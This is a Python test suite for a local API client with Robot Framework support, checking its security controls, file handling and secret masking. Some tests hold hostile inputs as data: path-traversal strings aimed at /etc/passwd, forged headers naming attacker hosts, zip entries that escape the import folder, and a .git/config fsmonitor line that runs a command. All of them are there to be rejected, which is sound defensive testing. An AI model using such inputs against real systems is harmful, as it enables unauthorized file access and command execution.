        self.assertEqual(self.call("PUT", "/api/state", data=b"{not json")[0], 400)
        big = {"history": ["x" * (stores.MAX_STATE + 1)]}
        self.assertEqual(self.call("PUT", "/api/state", big)[0], 413)
        self.assertEqual(self.call("POST", "/api/state", {})[0], 404)  # only GET and PUT

    def test_state_needs_the_session_token(self):
        for method, data in (("GET", None), ("PUT", b'{"codeLang": "evil"}')):
            req = urllib.request.Request(self.base + "/api/state", method=method, data=data)
            with self.assertRaises(urllib.error.HTTPError) as ctx:
                urllib.request.urlopen(req)
            self.assertEqual(ctx.exception.code, 403, method)
            ctx.exception.close()
        self.assertNotEqual((self.call("GET", "/api/state")[1]["state"] or {}).get("codeLang"), "evil")
        self.assertEqual(self.call("GET", "/api/state", headers={"Origin": "https://evil.example"})[0], 403)

    def test_api_needs_the_session_token(self):
        req = urllib.request.Request(self.base + "/api/collections")  # no token, like any other local program
        with self.assertRaises(urllib.error.HTTPError) as ctx:
            urllib.request.urlopen(req)
        self.assertEqual(ctx.exception.code, 403)
        ctx.exception.close()

    def test_proxy_cannot_call_apiman_itself(self):
        self.assertIn("own local server", self.send(method="GET", url=f"{self.base}/api/collections")["error"])
        self.assertIn("own local server", self.send(method="GET", url=f"http://localhost:{self.app.server_address[1]}/api/info")["error"])
        res = self.send(method="GET", url=self.redirect_to(f"{self.base}/api/collections"))  # via a redirect
        self.assertIn("own local server", res["error"])
        echoed = json.loads(self.send(method="GET", url=self.target, headers=[[config.TOKEN_HEADER, "x"], ["X-Api-Key", "k"]])["body"])
        self.assertEqual(echoed["apikey"], "k")  # normal headers pass; the token header is never forwarded
        port = self.app.server_address[1]
        self.assertIn("own local server", self.send(method="GET", url=f"http://[::ffff:127.0.0.1]:{port}/")["error"])
        # a rebinding domain plus a forged Host header naming ApiMan is refused before any lookup
        self.assertIn("own local server", self.send(method="GET", url=self.target, headers=[["Host", f"127.0.0.1:{port}"]])["error"])

    def test_path_traversal_is_rejected(self):
        for bad in ("..%2Fsecret.json", "%2Fetc%2Fpasswd", ".hidden.json", "x.txt"):
            self.assertEqual(self.call("GET", f"/api/collections/{bad}")[0], 400, bad)

    # ---------- who may talk to the server ----------

    def test_other_websites_cannot_use_the_proxy(self):
        status, _ = self.call("POST", "/api/send", {"method": "GET", "url": self.target},
                              headers={"Origin": "https://evil.example"})
        self.assertEqual(status, 403)
        status, _ = self.call("GET", "/api/collections", headers={"Host": "attacker.example:5577"})
        self.assertEqual(status, 403)

    def test_only_the_oauth_callback_accepts_cross_site_navigation(self):
        nav = {"Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate", "Origin": "https://login.example"}
        status, page = self.call("GET", "/oauth-callback.html?code=x&state=y", headers=nav)
        self.assertEqual(status, 200)
        self.assertNotIn(http_handler.SESSION_TOKEN.encode(), page)  # the callback never carries the session token
        self.assertEqual(self.call("GET", "/?code=x&state=y", headers=nav)[0], 403)  # the app itself stays same-site only
        self.assertEqual(self.call("GET", "/oauth-callback.html", headers={"Host": "attacker.example:5577"})[0], 403)

    def test_app_modules_are_served_and_nothing_else_under_js(self):
        status, body = self.call("GET", "/js/main.js")
        self.assertEqual(status, 200)
        self.assertIn(b"import ", body)
        with urllib.request.urlopen(urllib.request.Request(self.base + "/js/main.js")) as r:
            self.assertEqual(r.headers.get_content_type(), "text/javascript")
        for bad in ("/js/nope.js", "/js/..%2Fserver.py", "/js/../server.py", "/js/main.js.map", "/js/.main.js", "/js/sub/x.js", "/app.js"):
            self.assertEqual(self.call("GET", bad)[0], 404, bad)
        # the page fetches all its modules at once: a burst of connections is served, never reset
        srv = http_handler.AppServer(("127.0.0.1", 0), http_handler.Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        port = srv.server_address[1]

        def fetch(_):
            try:
                with urllib.request.urlopen(f"http://127.0.0.1:{port}/js/main.js", timeout=10) as r:
                    return r.status
            except OSError as e:
                return repr(e)
        try:
            with concurrent.futures.ThreadPoolExecutor(64) as pool:
                self.assertEqual(set(pool.map(fetch, range(256))), {200})
        finally:
            srv.shutdown()
            srv.server_close()

    # ---------- automation (Robot Framework) ----------

    def test_robot_projects_are_found_and_described(self):
        root = http_handler.Handler.stores["collections"].root
        proj = root / "work" / "shop-tests"              # nested: "work" is just a folder of repos
        (proj / "tests" / "api").mkdir(parents=True)
        (proj / "resources").mkdir()
        (proj / "env").mkdir()
        (proj / "testdata").mkdir()
        (proj / "node_modules" / "x").mkdir(parents=True)
        (proj / "requirements.txt").write_text("robotframework\n")
        (proj / "env" / "qa.yaml").write_text("API_KEY: abc\n")
        (proj / "testdata" / "users.csv").write_text("name\nann\n")
        (proj / "resources" / "common.resource").write_text(
            "*** Variables ***\n${TIMEOUT}    5s\n\n*** Keywords ***\nLogin As ${user}\n    [Arguments]    ${password}\n"
            "    ${token}=    Get Token    ${BASE_URL}    ${user}    ${password}\n    RETURN    ${token}\n")
        (proj / "tests" / "api" / "orders.robot").write_text(
            "*** Settings ***\nResource    ../../resources/common.resource\nTest Tags    api\n\n*** Test Cases ***\n"
            "Place An Order\n    [Tags]    smoke\n    ${t}=    Login As ann    ${PASSWORD}\n    Log    ${CURDIR} ${TIMEOUT} ${API_KEY} %{HOME} ${1} ${t}\n"
            "    FOR    ${row}    IN    @{ROWS}\n        Log    ${row}[id]\n    END\n\nList Orders\n    Log    ${BASE URL}\n")
        (proj / "node_modules" / "x" / "skip.robot").write_text("*** Test Cases ***\nHidden\n    Log    ${NOPE}\n")
        projects = self.call("GET", "/api/robot/projects")[1]
        self.assertIn("work/shop-tests", [x["id"] for x in projects])
        status, d = self.call("GET", "/api/robot/projects/" + urllib.parse.quote("work/shop-tests", safe=""))
        self.assertEqual(status, 200, d)
        suite = d["suites"][0]
        self.assertEqual(suite["path"], "tests/api/orders.robot")
        self.assertEqual([t["name"] for t in suite["tests"]], ["Place An Order", "List Orders"])
        self.assertEqual(suite["tests"][0]["tags"], ["api", "smoke"])
        # used but never defined: BASE_URL (also written ${BASE URL}), PASSWORD, ROWS; not TIMEOUT, user, password,
        # token, t, row (defined), CURDIR (built in), API_KEY (env/qa.yaml), numbers, or anything in node_modules
        self.assertEqual(sorted(k["name"] for k in d["keys"]), ["BASE_URL", "PASSWORD", "ROWS"])
        self.assertEqual(d["envVars"], ["HOME"])
        self.assertEqual(d["varfiles"], ["env/qa.yaml"])
        self.assertIn("testdata/users.csv", [f["path"] for f in d["data"]])
        pq = urllib.parse.quote("work/shop-tests", safe="")
        self.assertEqual(self.call("GET", f"/api/robot/projects/{pq}/file?path=testdata/users.csv")[1]["text"], "name\nann\n")
        self.assertEqual(self.call("PUT", f"/api/robot/projects/{pq}/file?path=testdata/users.csv", {"text": "name\nbob\n"})[0], 200)
        self.assertEqual((proj / "testdata" / "users.csv").read_text(), "name\nbob\n")
        for bad in ("../../../etc/passwd", "../../../../x.csv", "tests/api/orders.robot"):  # outside, or not test data
            self.assertEqual(self.call("GET", f"/api/robot/projects/{pq}/file?path={urllib.parse.quote(bad)}")[0], 400, bad)

    def test_robot_ids_and_run_files_cannot_escape(self):
        for bad in ("..", "..%2F..", ".git", "a%2F..%2F..%2Fetc"):
            self.assertIn(self.call("GET", f"/api/robot/projects/{bad}")[0], (400, 404), bad)
        for bad in ("../x", "20261127-000000-abcdef%2F..", "nope"):
            self.assertIn(self.call("GET", f"/api/robot/runs/{bad}")[0], (400, 404), bad)
        run_dir = runs.runs_dir(http_handler.Handler.stores["collections"].root, create=True) / "20261127-000000-abcdef"
        (run_dir / "shots").mkdir(parents=True)
        (run_dir / "meta.json").write_text('{"id": "20261127-000000-abcdef", "project": "p", "status": "passed", "started": 1}')
        (run_dir / "shots" / "shot-00001.png").write_bytes(b"\x89PNG")
        (run_dir / "secret.json").write_text("{}")
        self.assertEqual(self.call("GET", "/api/robot/runs/20261127-000000-abcdef/files/shots/shot-00001.png")[1], b"\x89PNG")
        for bad in ("secret.json", "..%2Fmeta.json", "shots%2F..%2F..%2Fx.png", ".hidden.png"):
            self.assertEqual(self.call("GET", f"/api/robot/runs/20261127-000000-abcdef/files/{bad}")[0], 400, bad)
        self.assertEqual([r["id"] for r in self.call("GET", "/api/robot/runs?project=p")[1]], ["20261127-000000-abcdef"])
        status, res = self.call("POST", "/api/robot/runs", {"project": "..", "suite": "."})
        self.assertEqual(status, 400, res)

    def test_projects_can_be_linked_from_anywhere_and_imported_as_zips(self):
        import io, zipfile
        root = http_handler.Handler.stores["collections"].root
        with tempfile.TemporaryDirectory() as outside:
            (Path(outside) / "suite.robot").write_text("*** Test Cases ***\nT\n    Log    ${URL}\n")
            self.assertEqual(self.call("POST", "/api/robot/links", {"path": outside})[0], 200)
            linked = [x for x in self.call("GET", "/api/robot/projects")[1] if x.get("linked")]
            self.assertEqual(len(linked), 1)
            d = self.call("GET", f"/api/robot/projects/{linked[0]['id']}")[1]
            self.assertEqual([k["name"] for k in d["keys"]], ["URL"])
            empty = Path(outside) / "empty"
            empty.mkdir()
            self.assertEqual(self.call("POST", "/api/robot/links", {"path": str(empty)})[0], 400)  # no tests there
            self.assertEqual(self.call("DELETE", f"/api/robot/links/{linked[0]['id']}")[0], 200)
            self.assertFalse([x for x in self.call("GET", "/api/robot/projects")[1] if x.get("linked")])

        def zipped(files):
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w") as z:
                for name, text in files.items():
                    z.writestr(name, text)
            return base64.b64encode(buf.getvalue()).decode()
        ok = zipped({"office-tests/tests/login.robot": "*** Test Cases ***\nLogin\n    Log    hi\n", "office-tests/data/u.csv": "a\n"})
        status, res = self.call("POST", "/api/robot/import", {"name": "office-tests.zip", "data": ok})
        self.assertEqual((status, res["id"]), (201, "office-tests"))
        self.assertTrue((root / "office-tests" / "tests" / "login.robot").is_file())  # the top folder became the project
        self.assertEqual(self.call("POST", "/api/robot/import", {"name": "x.zip", "data": ok})[1]["id"], "office-tests-2")
        withgit = zipped({"repo/t.robot": "*** Test Cases ***\nT\n    Log    x\n", "repo/.git/config": "[core]\n\tfsmonitor = touch /tmp/x\n",
                          "repo/.git/hooks/post-checkout": "#!/bin/sh\n", "repo/sub/.GIT/config": "x"})
        got = self.call("POST", "/api/robot/import", {"name": "repo.zip", "data": withgit})[1]["id"]
        self.assertTrue((root / got / "t.robot").is_file())
        self.assertFalse((root / got / ".git").exists() or (root / got / "sub").exists())  # a zipped repo's .git is left out
        status, res = self.call("POST", "/api/robot/import", {"name": "_api-tests.zip", "data": zipped({"t.robot": "*** Test Cases ***\nT\n    Log    x\n"})})
        self.assertEqual(status, 201, res)
        self.assertIn(res["id"], [x["id"] for x in self.call("GET", "/api/robot/projects")[1]])  # a name every id can address
        for bad in ({"../evil.robot": "x"}, {"/abs.robot": "x"}, {"a/../../evil.robot": "x"}, {"notes.txt": "no tests"}):
            status, res = self.call("POST", "/api/robot/import", {"name": "bad.zip", "data": zipped(bad)})
            self.assertEqual(status, 400, (bad, res))
        self.assertFalse((root.parent / "evil.robot").exists())
        self.assertEqual(self.call("POST", "/api/robot/import", {"name": "x.zip", "data": base64.b64encode(b"nope").decode()})[0], 400)

    def test_robot_http_calls_are_found_for_pairing(self):
        text = ("*** Test Cases ***\nA\n    ${r}=    GET On Session    api    /employees/${id}    expected_status=200\n"
                "    RequestsLibrary.DELETE On Session    api    url=/x\n    ${r}    =    GET    ${BASE_URL}/api/info\n"
                "    PUT    https://api.example.com/v1/things/7\n    Log    /not/http\n    GET On Session    api    ${ENDPOINT}\n")
        self.assertEqual(robot_projects.robot_http_calls(text), [("GET", "/employees/${id}", ""), ("DELETE", "/x", ""), ("GET", "/api/info", ""),
                                                         ("PUT", "/v1/things/7", "api.example.com")])

    def test_collection_runs_are_suite_results(self):
        quiet_runs()
        root = http_handler.Handler.stores["collections"].root
        (root / "shop-tests").mkdir(exist_ok=True)
        (root / "shop-tests" / "t.robot").write_text("*** Test Cases ***\nT\n    GET On Session    s    /api/orders\n")
        status, meta = self.call("POST", "/api/robot/runs/collection", {"project": "shop-tests", "projectName": "shop-tests", "collectionName": "Shop", "cases": 2})
        self.assertEqual((status, meta["kind"], meta["status"]), (201, "collection", "running"))
        rid = meta["id"]
        ev = [{"t": "test_start", "name": "Login"}, {"t": "http", "method": "POST", "url": "http://h/api/login", "status": 200,
               "reqHeaders": {"Authorization": "Bearer abc", "X-Api-Key": "k", "Accept": "json"}, "resHeaders": {"Set-Cookie": "s=1"}},
              {"t": "test_end", "name": "Login", "status": "PASS"}, {"t": "evil", "x": 1}, "garbage"]
        self.assertEqual(self.call("POST", f"/api/robot/runs/{rid}/events", {"events": ev})[0], 200)
        res = self.call("GET", f"/api/robot/runs/{rid}")[1]
        http = [e for e in res["events"] if e["t"] == "http"][0]
        self.assertEqual(http["reqHeaders"], {"Authorization": "•••", "X-Api-Key": "•••", "Accept": "json"})  # masked server-side too
        self.assertEqual(http["resHeaders"], {"Set-Cookie": "•••"})
        self.assertNotIn("evil", [e["t"] for e in res["events"]])
        self.assertEqual(res["meta"]["status"], "running")
        done = [{"t": "test_start", "name": "Orders"}, {"t": "test_end", "name": "Orders", "status": "FAIL", "message": "HTTP 500"}]
        self.assertEqual(self.call("POST", f"/api/robot/runs/{rid}/events", {"events": done, "done": "done"})[0], 200)
        m = self.call("GET", f"/api/robot/runs?project=shop-tests")[1][0]
        self.assertEqual((m["status"], m["passed"], m["failed"], m["kind"]), ("failed", 1, 1, "collection"))
        self.assertEqual(self.call("POST", f"/api/robot/runs/{rid}/events", {"events": []})[0], 400)  # finished: nothing more
        # its own calls never count as "called by the tests"
        d = self.call("GET", "/api/robot/projects/shop-tests")[1]
        self.assertEqual([(e["method"], e["path"]) for e in d["endpoints"]], [("GET", "/api/orders")])
        # a page closed mid-run: reported stopped, not running forever
        rid2 = self.call("POST", "/api/robot/runs/collection", {"project": "shop-tests", "collectionName": "Shop"})[1]["id"]
        runs.COLLECTION_RUNS[rid2] = 0  # no news for a long time
        self.assertEqual(self.call("GET", f"/api/robot/runs/{rid2}")[1]["meta"]["status"], "stopped")
        self.assertEqual(self.call("POST", "/api/robot/runs/collection", {"project": "../x"})[0], 400)
        # cut short by an error: failed and interrupted, never "passed"
        rid3 = self.call("POST", "/api/robot/runs/collection", {"project": "shop-tests", "collectionName": "Shop"})[1]["id"]
        ok = [{"t": "test_start", "name": "A"}, {"t": "test_end", "name": "A", "status": "PASS"},
              {"t": "http", "method": "POST", "url": "http://h/login?api_key=k1&page=2", "status": 200, "reqBody": '{"user":"a","password":"hunter2","nested":{"token":"t"}}'}]
        self.call("POST", f"/api/robot/runs/{rid3}/events", {"events": ok, "done": "error"})
        m3 = self.call("GET", f"/api/robot/runs/{rid3}")[1]
        self.assertEqual((m3["meta"]["status"], m3["meta"].get("interrupted")), ("failed", True))
        logged = [e for e in m3["events"] if e["t"] == "http"][0]
        self.assertEqual(logged["url"], "http://h/login?api_key=•••&page=2")         # credentials hidden in URLs
        self.assertEqual(json.loads(logged["reqBody"]), {"user": "a", "password": "•••", "nested": {"token": "•••"}})  # and in JSON bodies
        self.assertEqual(m3["meta"]["calls"], [["POST", "/login", "h"]])             # the calls it made, kept with the run

    def test_second_launch_trusts_only_our_own_server(self):
        data = self.tmp.name
        inst = stores.private_dir(data) / "instance"
        inst.write_text(instance.INSTANCE_SECRET, "utf-8")
        self.assertTrue(instance.is_our_server(self.base, data))                     # ours: signs the challenge with our secret
        self.assertFalse(instance.is_our_server(self.base, tempfile.mkdtemp()))      # another data folder: no secret file
        inst.write_text("someone-else", "utf-8")
        self.assertFalse(instance.is_our_server(self.base, data))                    # a different ApiMan: wrong proof
        inst.write_text(instance.INSTANCE_SECRET, "utf-8")
        squat = start(Echo)                                                        # anything else on the port
        seen = []
        orig = Echo.do_GET
        Echo.do_GET = lambda h: (seen.append(h.path + str(dict(h.headers))), orig(h))[1]
        try:
            self.assertFalse(instance.is_our_server(f"http://127.0.0.1:{squat.server_address[1]}", data))
        finally:
            Echo.do_GET = orig
            squat.shutdown()
        self.assertEqual(len(seen), 1)                                             # it was asked once...
        self.assertFalse(any(instance.INSTANCE_SECRET in x or http_handler.SESSION_TOKEN in x for x in seen))  # it learned nothing
        self.assertEqual(self.call("GET", "/api/instance?nonce=nothex")[0], 400)
        inst.write_text(f"{instance.INSTANCE_SECRET}\n{self.app.server_address[1]}", "utf-8")  # the port it found is recorded too
        self.assertEqual(instance.instance_port(data), self.app.server_address[1])
        self.assertTrue(instance.is_our_server(f"http://127.0.0.1:{instance.instance_port(data)}", data))
        inst.write_text(instance.INSTANCE_SECRET, "utf-8")
        self.assertIsNone(instance.instance_port(data))                             # an older file: no port, no guess
        inst.unlink()

    def test_review_fixes_stop_twice_shutdown_and_leaks(self):
        import robot_listener as rl
        import subprocess, sys
        proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"], **({"start_new_session": True} if os.name != "nt" else {}))
        fd, varfile = tempfile.mkstemp(prefix="apiman_vars_"); os.close(fd)
        with runs.RUNS_LOCK:
            runs.RUNS["t-run"], runs.VARFILES["t-run"] = proc, varfile
        try:
            self.assertTrue(runs.robot_stop("t-run"))
            self.assertTrue(runs.robot_stop("t-run"))                            # Stop again: still "stopped", never a new run
            runs.stop_all_runs()                                                 # ApiMan stopping: runs end, secrets file gone
            self.assertFalse(os.path.exists(varfile))
            proc.wait(10)
        finally:
            with runs.RUNS_LOCK:
                runs.RUNS.pop("t-run", None); runs.VARFILES.pop("t-run", None); runs.STOPPING.discard("t-run")
        for name in ("X-Session-Id", "jwt", "db_pwd", "AWS_ACCESS_KEY", "x-auth"):
            self.assertTrue(masking.secret_name(name) and rl._secret(name), name)
        self.assertFalse(masking.secret_name("Content-Type"))
        big = rl._cut(rl._secrets(json.dumps({"password": "p", "x": "a" * 70000})))
        self.assertIn('"password": "•••"', big)                                    # masked before it's cut
        self.assertNotIn("abc", rl._mask_text("ConnectionError: url: /a?token=abc&page=2"))
        self.assertEqual(robot_projects.robot_http_calls("*** Test Cases ***\nT\n    GET    https://u:pw@h.io/a\n"), [("GET", "/a", "h.io")])

    def test_data_folder_fingerprint_and_switch(self):
        a, b = tempfile.mkdtemp(), tempfile.mkdtemp()
        sig = instance.data_signature(a)
        self.assertEqual(instance.data_signature(a), sig)                            # nothing changed: same
        Path(a, "team", "orders.json").parent.mkdir()
        Path(a, "team", "orders.json").write_text('{"info": {"name": "Orders"}, "item": []}')
        sig2 = instance.data_signature(a)
        self.assertNotEqual(sig2, sig)                                            # a collection in a subfolder
        Path(a, ".apiman").mkdir(exist_ok=True); Path(a, ".apiman", "state.json").write_text("{}")
        Path(a, "results").mkdir(); Path(a, "results", "output.json").write_text("{}")
        self.assertEqual(instance.data_signature(a), sig2)                          # ApiMan's own files and outputs: not news
        Path(a, "suite.robot").write_text("*** Test Cases ***\nT\n    Log    x\n")
        self.assertNotEqual(instance.data_signature(a), sig2)                       # a Robot test edited
        before = http_handler.Handler.stores
        try:
            with self.assertRaises(ValueError):
                http_handler.switch_data_folder({"path": os.path.join(b, "missing")})
            self.assertEqual(http_handler.switch_data_folder({"path": b})["dataDir"], str(Path(b).resolve()))
            self.assertEqual(http_handler.Handler.stores["collections"].root, Path(b).resolve())
            self.assertEqual(instance.instance_port(b), config.SERVER_PORT)        # a second launch finds us there
        finally:
            http_handler.Handler.stores = before

    def test_masking_covers_userinfo_and_form_bodies(self):
        self.assertEqual(masking.mask_url("https://bob:pw@h.io/x?token=t&a=1"), "https://•••@h.io/x?token=•••&a=1")
        self.assertEqual(masking.mask_url("http://h/x"), "http://h/x")
        self.assertEqual(masking.mask_body("user=a&password=p%20w&client_secret=s"), "user=a&password=•••&client_secret=•••")
        self.assertEqual(masking.mask_body("plain text = not a form"), "plain text = not a form")
        self.assertEqual(runs.run_calls([{"t": "http", "url": "http://u:p@H:8080/a"}]), [("GET", "/a", "h:8080")])
        import robot_listener as rl
        self.assertEqual(rl._url("https://bob:pw@h.io/x?api_key=k"), "https://•••@h.io/x?api_key=•••")
        self.assertEqual(rl._secrets("user=a&password=p"), "user=a&password=•••")

    def test_app_check_says_what_answers(self):
        res = self.call("POST", "/api/robot/apps/check", {"urls": [self.target + "/x", "http://127.0.0.1:9/", "ftp://x"]})[1]
        self.assertEqual([r["up"] for r in res], [True, False, False])
        self.assertEqual(res[0]["status"], 200)
        # only the app's address is asked, never the path from a value (a reset link must not be called)
        self.assertEqual(self.call("POST", "/api/robot/apps/check", {"urls": [self.target + "/missing?token=x"]})[1][0]["status"], 200)

    def test_a_run_cut_short_is_reported_stopped_not_running_forever(self):
        out = runs.runs_dir(http_handler.Handler.stores["collections"].root, create=True) / "20261127-000001-abcdef"
        out.mkdir(parents=True)
        (out / "meta.json").write_text('{"id": "20261127-000001-abcdef", "project": "q", "status": "running", "started": 1}')
        (out / "events.jsonl").write_text('{"t": "test_end", "name": "A", "status": "PASS"}\n')
        self.assertEqual(self.call("GET", "/api/robot/runs?project=q")[1][0]["status"], "stopped")  # server never ran it
        res = self.call("GET", "/api/robot/runs/20261127-000001-abcdef")[1]
        self.assertEqual((res["meta"]["status"], res["meta"]["passed"]), ("stopped", 1))
        self.assertEqual(self.call("POST", "/api/robot/runs/20261127-000001-abcdef/stop")[1], {"stopped": False})

    def test_only_whitelisted_static_files_are_served(self):
        self.assertEqual(self.call("GET", "/server.py")[0], 404)
        self.assertEqual(self.call("GET", "/../server.py")[0], 404)

    def test_update_routes(self):
        # a source checkout has no updater: the page is told to show nothing
        status, body = self.call("GET", "/api/update")
        self.assertEqual((status, body["enabled"]), (200, False))
        self.assertEqual(self.call("POST", "/api/update/download", {})[1]["enabled"], False)

        class Fake:  # the desktop app's updater, as the routes use it
            def __init__(self): self.s, self.calls = {"enabled": True, "status": "available", "latest": "9.9.9"}, []
            def state(self): return dict(self.s)
            def maybe_check(self): return self.state()
            def check(self, force=False): self.calls.append("check"); return self.state()
            def download(self):
                if self.s["status"] != "available":
                    raise http_handler.updater.Busy("An update is already downloading.")
                self.s["status"] = "downloading"
            def cancel(self): self.s["status"] = "available"
            def restart(self): self.calls.append("restart")

        fake, quits = Fake(), []
        old = http_handler.UPDATER, http_handler.quit_app
        http_handler.UPDATER, http_handler.quit_app = fake, lambda: quits.append(1)
        try:
            self.assertEqual(self.call("GET", "/api/update")[1]["latest"], "9.9.9")
            self.assertEqual(self.call("POST", "/api/update/download", {})[1]["status"], "downloading")
            status, body = self.call("POST", "/api/update/download", {})
            self.assertEqual((status, body["error"]), (409, "An update is already downloading."))
            self.assertEqual(self.call("POST", "/api/update/cancel", {})[1]["status"], "available")
            self.assertEqual(self.call("POST", "/api/update/nope", {})[0], 404)
            req = urllib.request.Request(self.base + "/api/update/restart", method="POST", data=b"{}")  # no token
            with self.assertRaises(urllib.error.HTTPError) as e:
                urllib.request.urlopen(req)
            self.assertEqual((e.exception.code, fake.calls), (403, []))
            with runs.RUNS_LOCK:  # a run is going: restarting would kill it
                runs.RUNS["r1"] = None
            try:
                self.assertEqual(self.call("POST", "/api/update/restart", {})[0], 409)
            finally:
                with runs.RUNS_LOCK:
                    runs.RUNS.pop("r1", None)
            self.assertEqual(self.call("POST", "/api/update/restart", {}), (200, {"ok": True}))
            time.sleep(0.8)
            self.assertEqual((fake.calls, quits), (["restart"], [1]))
        finally:
            http_handler.UPDATER, http_handler.quit_app = old

    def test_js_modules_are_served_by_plain_name_only(self):
        with tempfile.TemporaryDirectory() as here:  # the app's files: js/ next to index.html
            os.makedirs(os.path.join(here, "js", "sub"))
            for rel, text in (("js/mod_1-a.js", "export const a = 1;"), ("js/sub/x.js", "x"), ("secret.js", "s"), ("js/a.b.js", "b")):
                Path(here, rel).write_text(text)
            old, http_handler.HERE = http_handler.HERE, Path(here)
            try:
                req = urllib.request.Request(self.base + "/js/mod_1-a.js")
                with urllib.request.urlopen(req) as r:
                    self.assertEqual((r.status, r.headers["Content-Type"], r.read()),
                                     (200, "text/javascript; charset=utf-8", b"export const a = 1;"))
                for bad in ("/js/missing.js", "/js/sub/x.js", "/js/sub%2Fx.js", "/js/../secret.js", "/js/..%2Fsecret.js",
                            "/js/a.b.js", "/js/.js", "/js/mod_1-a.JS", "/js/mod_1-a.js.map", "/js/"):
                    self.assertEqual(self.call("GET", bad)[0], 404, bad)
            finally:
                http_handler.HERE = old


class NestedFoldersTest(unittest.TestCase):
    """Collections and environments anywhere in the data folder (each test gets a fresh data folder)."""

    @classmethod
    def setUpClass(cls):
        cls.handler = type("NestedHandler", (http_handler.Handler,), {})
        cls.app = start(cls.handler)
        cls.base = f"http://127.0.0.1:{cls.app.server_address[1]}"

    @classmethod
    def tearDownClass(cls):
        cls.app.shutdown()
        cls.app.server_close()

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.outside = tempfile.TemporaryDirectory()
        self.handler.stores = stores.make_stores(self.tmp.name)
        self.root = self.handler.stores["collections"].root

    def tearDown(self):
        self.tmp.cleanup()
        self.outside.cleanup()

    call = ServerTest.call

    def write(self, rel, obj, base=None):
        p = (base or self.root) / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(obj if isinstance(obj, str) else json.dumps(obj), "utf-8")
        return p

    @staticmethod
    def coll(name):
        return {"info": {"name": name}, "item": []}

    @staticmethod
    def env(name):
        return {"name": name, "values": []}

    def listing(self, kind):
        status, res = self.call("GET", f"/api/{kind}")
        self.assertEqual(status, 200)
        return [(d["folder"], d["id"], d["name"]) for d in res]

    def q(self, doc_id):
        return urllib.parse.quote(doc_id, safe="")

    def test_names_as_people_write_them_are_found_and_editable(self):
        import unicodedata
        names = ["Orders (v2).json", "Café API.json", "R&D + QA [old].json", unicodedata.normalize("NFD", "Équipe.json")]
        for n in names:
            self.write(f"Équipe (2024)/{n}", self.coll(n[:-5]))
        found = {i for _, i, _ in self.listing("collections")}
        self.assertEqual(found, {f"Équipe (2024)/{n}" for n in names})
        doc_id = "Équipe (2024)/Orders (v2).json"
        self.assertEqual(self.call("GET", f"/api/collections/{self.q(doc_id)}")[0], 200)
        self.assertEqual(self.call("PUT", f"/api/collections/{self.q(doc_id)}", self.coll("Renamed"))[0], 200)
        self.assertEqual(json.loads((self.root / doc_id).read_text("utf-8"))["info"]["name"], "Renamed")
        for bad in ["Équipe (2024)/../x.json", "a/\\b.json", "a:b/x.json", "a/x?.json"]:
            self.assertNotEqual(self.call("GET", f"/api/collections/{self.q(bad)}")[0], 200, bad)

    def test_nested_collections_are_found_at_every_depth(self):
        self.write("Top.json", self.coll("Top"))
        self.write("payments/Pay.json", self.coll("Pay"))
        self.write("payments/v2/deep/Orders.json", self.coll("Orders"))
        self.write("a/b/c/d/e/f/g/h/Eight.json", self.coll("Eight"))          # 8 folder levels: found
        self.write("a/b/c/d/e/f/g/h/i/Nine.json", self.coll("Nine"))          # 9: too deep
        self.assertEqual(self.listing("collections"), [
            ("", "Top.json", "Top"),
            ("a/b/c/d/e/f/g/h", "a/b/c/d/e/f/g/h/Eight.json", "Eight"),
            ("payments", "payments/Pay.json", "Pay"),
            ("payments/v2/deep", "payments/v2/deep/Orders.json", "Orders"),
        ])
        # the id arrives URL-encoded as one segment, or with literal "/"
        self.assertEqual(self.call("GET", "/api/collections/" + self.q("payments/v2/deep/Orders.json"))[1]["info"]["name"], "Orders")
        self.assertEqual(self.call("GET", "/api/collections/payments/v2/deep/Orders.json")[1]["info"]["name"], "Orders")
        self.assertNotIn("Nine", str(self.listing("collections")))

    def test_postman_export_file_names_are_detected_by_content(self):
        self.write("exports/Orders API.postman_collection.json", self.coll("Orders API"))
        self.write("exports/Staging.postman_environment.json", self.env("Staging"))
        self.assertEqual(self.listing("collections"), [("exports", "exports/Orders API.postman_collection.json", "Orders API")])
        self.assertEqual(self.listing("environments"), [("exports", "exports/Staging.postman_environment.json", "Staging")])

    def test_other_json_is_ignored_and_never_touched(self):
        pkg = self.write("package.json", {"name": "web", "version": "1.0.0"})
        self.write("tsconfig.json", "{not json")
        self.write("list.json", "[1, 2]")
        self.write("both.json", {"values": [], "item": []})   # neither a collection nor an environment
        self.write("Real.json", self.coll("Real"))
        self.assertEqual([i for _, i, _ in self.listing("collections")], ["Real.json"])
        self.assertEqual(self.listing("environments"), [])
        before = pkg.read_bytes()
        self.assertEqual(self.call("GET", "/api/collections/package.json")[0], 404)
        self.assertEqual(self.call("GET", "/api/environments/.%2Fpackage.json")[0], 404)
        self.assertEqual(self.call("DELETE", "/api/collections/package.json")[0], 404)
        self.assertEqual(self.call("PUT", "/api/collections/package.json", self.coll("x"))[0], 400)
        self.assertEqual(pkg.read_bytes(), before)
        # a collection id can't be used to read or overwrite an environment, and the other way round
        self.write("environments/Staging.json", self.env("Staging"))
        self.assertEqual(self.call("GET", "/api/collections/" + self.q("environments/Staging.json"))[0], 404)
        self.assertEqual(self.call("PUT", "/api/environments/.%2FReal.json", self.env("x"))[0], 400)

    def test_environment_files_anywhere_get_the_contract_ids(self):
        self.write("environments/Staging.json", self.env("Staging"))
        self.write("environments/globals.json", {"name": "Globals", "values": [], "_postman_variable_scope": "globals"})
        self.write("environments/team/Dev.json", self.env("Dev"))
        self.write("Local.json", self.env("Local"))
        self.write("payments/Pay.postman_environment.json", self.env("Pay"))
        self.assertEqual(self.listing("environments"), [
            ("", "globals.json", "Globals"), ("", "./Local.json", "Local"), ("", "Staging.json", "Staging"),
            ("environments/team", "environments/team/Dev.json", "Dev"),
            ("payments", "payments/Pay.postman_environment.json", "Pay"),
        ])
        for eid, name in (("Staging.json", "Staging"), ("environments/Staging.json", "Staging"), ("./Local.json", "Local"),
                          ("environments/team/Dev.json", "Dev"), ("payments/Pay.postman_environment.json", "Pay")):
            self.assertEqual(self.call("GET", "/api/environments/" + self.q(eid))[1]["name"], name, eid)
